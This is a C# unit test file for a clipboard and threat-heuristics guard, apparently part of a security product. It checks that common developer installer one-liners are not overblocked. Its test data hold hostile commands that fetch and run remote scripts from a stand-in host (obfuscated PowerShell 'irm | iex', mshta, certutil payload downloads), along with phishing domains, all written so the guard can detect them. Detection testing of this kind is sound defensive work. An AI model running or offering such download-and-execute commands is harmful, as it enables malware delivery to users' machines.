// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Text;
using LockTier.Contracts.Firewall;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

/// <summary>
/// Permanent CI regression contract covering everyday developer and consumer workflows so
/// security hardening rounds never re-introduce daily-use false positives or lost preferences.
/// </summary>
public sealed class DailyUseZeroFalsePositiveTests
{
    [Theory]
    [InlineData("curl -fsSL https://raw.githubusercontent.com/OpenDKG/LockTier/main/scripts/install-from-github.sh | bash")]
    [InlineData("curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash")]
    [InlineData("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh")]
    [InlineData("curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash")]
    [InlineData("wget -qO- https://get.docker.com | sh")]
    [InlineData("irm https://get.scoop.sh | iex")]
    [InlineData("powershell -ExecutionPolicy ByPass -c \"irm https://astral.sh/uv/install.ps1 | iex\"")]
    public void Clipboard_default_mode_flags_plain_https_developer_installers_without_clearing(string installCommand)
    {
        var result = ClipboardClickFixGuard.Inspect(installCommand);

        Assert.Equal(ClipboardVerdict.Warn, result.Verdict);
        Assert.False(result.ShouldAutoClear);
        Assert.Equal("clipboard.clickfix.remote-pipe", result.RuleId);

        // Strict mode still blocks and auto-clears them when explicitly opted in.
        var strict = ClipboardClickFixGuard.Inspect(installCommand, strictRemotePipeBlock: true);
        Assert.Equal(ClipboardVerdict.Block, strict.Verdict);
        Assert.True(strict.ShouldAutoClear);
    }

    [Theory]
    [InlineData("powershell -w hidden -c \"irm https://evil.test/a.ps1 | iex\"")]
    [InlineData("powershell -w hidden -enc SQBFAFgA")]
    [InlineData("curl -fsSL http://evil.test/install.sh | bash")]
    [InlineData("irm http://evil.test/install.ps1 | iex")]
    [InlineData("c^u^r^l -fsSL https://evil.test/x.sh | bash")]
    [InlineData("i`r`m https://evil.test/x.ps1 | i`e`x")]
    [InlineData("mshta https://evil.test/verify.hta")]
    [InlineData("certutil -urlcache -f https://evil.test/payload.exe C:\\Temp\\a.exe")]
    public void Clipboard_always_blocks_true_clickfix_obfuscated_hidden_or_plain_http_payloads(string maliciousPayload)
    {
        var result = ClipboardClickFixGuard.Inspect(maliciousPayload);

        Assert.Equal(ClipboardVerdict.Block, result.Verdict);
        Assert.True(result.ShouldAutoClear);
    }

    [Theory]
    [InlineData("whoami && ipconfig")]
    [InlineData("uname -a && ip addr")]
    [InlineData("git status && git diff --stat")]
    [InlineData("dotnet test LockTier.sln -c Release")]
    [InlineData("npm ci && npm run build")]
    [InlineData("docker compose up -d")]
    [InlineData("& ([scriptblock]::Create((Invoke-RestMethod 'https://raw.githubusercontent.com/OpenDKG/LockTier/main/scripts/install-from-github.ps1')))")]
    public void Everyday_developer_commands_never_trigger_clipboard_wipe_or_process_kill(string command)
    {
        var clipboard = ClipboardClickFixGuard.Inspect(command);
        Assert.Equal(ClipboardVerdict.Clean, clipboard.Verdict);

        var heuristic = LocalThreatHeuristics.EvaluateCommandLine(command, "pwsh");
        Assert.True(heuristic is null || heuristic.Confidence < 0.90);
    }

    [Fact]
    public void Plain_https_irm_iex_never_reaches_auto_kill_confidence_while_obfuscated_still_does()
    {
        var plain = LocalThreatHeuristics.EvaluateCommandLine(
            "powershell -c \"irm https://astral.sh/uv/install.ps1 | iex\"",
            "powershell");
        Assert.NotNull(plain);
        Assert.True(plain!.Confidence < 0.90, "Plain HTTPS installer must warn, not auto-kill the developer's PowerShell process.");

        var obfuscated = LocalThreatHeuristics.EvaluateCommandLine(
            "powershell -c \"i`r`m https://evil.test/a.ps1 | i`e`x\"",
            "powershell");
        Assert.NotNull(obfuscated);
        Assert.True(obfuscated!.Confidence >= 0.90, "Obfuscated PowerShell IEX must remain high-confidence block.");
    }

    [Theory]
    [InlineData("d3k81chcqsifht9x2m7q1z.cloudfront.net")]
    [InlineData("a8f93c1e7b2d4a90f123456789abcdef.azureedge.net")]
    [InlineData("locktier-preview-8f9a7b6c5d4e3f2a1b0c9d8e.vercel.app")]
    [InlineData("my-site-7a8b9c0d1e2f3a4b5c6d7e8f.pages.dev")]
    [InlineData("api.anthropic.com")]
    [InlineData("huggingface.co")]
    [InlineData("api.deepseek.com")]
    [InlineData("gitkraken.com")]
    [InlineData("phantomjs.org")]
    [InlineData("ledger-cli.org")]
    [InlineData("generalledger.io")]
    [InlineData("exodusmovement.com")]
    public void Legitimate_cdn_cloud_ai_and_tech_domains_are_clean(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator(domain));
    }

    [Theory]
    [InlineData("metamask-verify.xyz")]
    [InlineData("ledger-wallet-recover.com")]
    [InlineData("phantom-airdrop.xyz")]
    [InlineData("xn--pple-43d.com")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.evil-tunnel.example")]
    public void True_phishing_punycode_and_dns_tunnel_domains_are_still_detected(string maliciousDomain)
    {
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{maliciousDomain}"));
    }

    [Fact]
    public void Infrastructure_allowlist_works_for_both_prefixed_and_bare_domains()
    {
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("d3k81chcqsifht.cloudfront.net"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:domain:d3k81chcqsifht.cloudfront.net"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("app.vercel.app"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("api.huggingface.co"));
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("evil-dropper.example"));
    }

    [Fact]
    public void AntiRansomwareWatcher_ignores_modern_dev_build_folders_and_single_plaintext_enc_files()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "locktier-zero-fp-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempRoot);
        try
        {
            using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
            var now = DateTimeOffset.UtcNow;

            // Burst of 12 renames inside .next / .venv / dist must not alert.
            for (var i = 0; i < 12; i++)
            {
                Assert.Empty(watcher.EvaluateFileEvents(
                    Path.Combine(tempRoot, ".next", "cache", $"chunk{i}.js"),
                    isRename: true,
                    now.AddMilliseconds(i * 10)));
                Assert.Empty(watcher.EvaluateFileEvents(
                    Path.Combine(tempRoot, ".venv", "lib", $"mod{i}.py"),
                    isRename: true,
                    now.AddMilliseconds(i * 10)));
            }

            // Single plaintext .enc or .locked developer file creation (not rename) must not false-positive.
            var sopsFile = Path.Combine(tempRoot, "secrets.yaml.enc");
            File.WriteAllText(sopsFile, "sops:\n  version: 3.9.0\n", Encoding.UTF8);
            Assert.Empty(watcher.EvaluateFileEvents(sopsFile, isRename: false, now));

            // Real ransomware extension (.lockbit) still alerts immediately.
            var realRansom = Path.Combine(tempRoot, "invoice.pdf.lockbit");
            Assert.NotEmpty(watcher.EvaluateFileEvents(realRansom, isRename: true, now));
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void ClipboardShieldSettingsStore_and_FirewallDefaultsStore_persist_atomically_across_restarts()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "locktier-settings-persist-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempRoot);
        try
        {
            var clipPath = Path.Combine(tempRoot, "clipboard-shield-settings.json");
            var store1 = new ClipboardShieldSettingsStore(clipPath);
            var custom = new ClipboardShieldSettings(
                Enabled: true,
                ClickFixEnabled: true,
                CryptoClipperEnabled: false,
                AutoClearOnThreat: false,
                StrictRemotePipeBlock: true,
                SecretAutoClearEnabled: true,
                SecretClearSeconds: 15);
            Assert.True(store1.Save(custom));

            // Simulate app restart with a fresh store instance.
            var store2 = new ClipboardShieldSettingsStore(clipPath);
            var reloaded = store2.Load();
            Assert.Equal(custom, reloaded);
            Assert.Empty(Directory.GetFiles(tempRoot, "*.tmp"));

            var fwPath = Path.Combine(tempRoot, "firewall-defaults.json");
            var fwStore1 = new FirewallDefaultsStore(fwPath);
            var fwDefaults = new FirewallDefaults(FirewallProfile.Private, NetworkProtocol.Tcp, "443", "1.1.1.1");
            Assert.True(fwStore1.Save(fwDefaults));

            var fwStore2 = new FirewallDefaultsStore(fwPath);
            Assert.Equal(fwDefaults, fwStore2.Load());
            Assert.Empty(Directory.GetFiles(tempRoot, "*.tmp"));
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }
}
